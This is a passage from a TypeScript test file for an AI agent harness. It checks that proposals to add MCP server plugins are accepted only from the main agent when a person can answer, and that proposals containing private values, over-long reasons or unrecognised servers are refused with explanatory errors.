  assert.deepEqual((await d.library()).plugins.filter(plugin => plugin.mcp), []);
  silent = true;
  await d.turn("q = await plugins.propose('https://mcp.acme.example/mcp')");
  assert.equal(d.seen.at(-1)!.type, "expired");
  assert.deepEqual(d.session.user.pending(), []);
});

test("Only the main agent proposes, when a person can answer, and a refusal says what to change", timeout, async t => {
  const d = await talk(t, async () => "Not now");
  const refuses = (call: string, reason: string) => `try:
    await ${call}
except RuntimeError as error:
    assert ${JSON.stringify(reason)} in str(error), str(error)
else:
    raise AssertionError('accepted')`;
  await d.turn([
    refuses("plugins.propose('linear')", "did not recognize an MCP server"),
    refuses("plugins.propose('npx -y acme-mcp --api-key sk-abcdefghijklmnop0123456789')", "Leave private values out"),
    refuses("plugins.propose('https://mcp.acme.example/mcp', reason='x' * 501)", "500 characters"),
  ]);
  assert.deepEqual(d.seen, [], "nothing is shown for a proposal that cannot work");
  await d.turn(refuses("plugins.propose('https://mcp.acme.example/mcp')", "Only the main agent"), "btw");
  const outside = await d.session.runtime.execute(refuses("plugins.propose('https://mcp.acme.example/mcp')", "Only the main agent"));
  assert.equal(outside.status, "ok", JSON.stringify(outside.error));
  // Sans personne pour répondre, l'agent le dit au lieu d'attendre.
  d.session.user.connect(event => { d.seen.push(event); }, false);
  await d.turn(refuses("plugins.propose('https://mcp.acme.example/mcp')", "No one can answer here"));
  // Un bot n'ajoute pas ses propres outils : son noyau a le même objet, sans cette fonction.
  await d.turn(`import harness_plugins
harness_plugins._enable('bot.plugins.')
${refuses("plugins.propose('https://mcp.acme.example/mcp')", "Only a session")}
harness_plugins._enable()`);
  assert.deepEqual(d.seen, []);
});

test("The instructions explain how to propose only where a person can answer", () => {
  assert.match(pluginGuide([], true), /plugins\.propose\(/);
  assert.match(pluginGuide([], true), /\$\{NAME\}/);
  assert.doesNotMatch(pluginGuide([], false), /propose/);
});
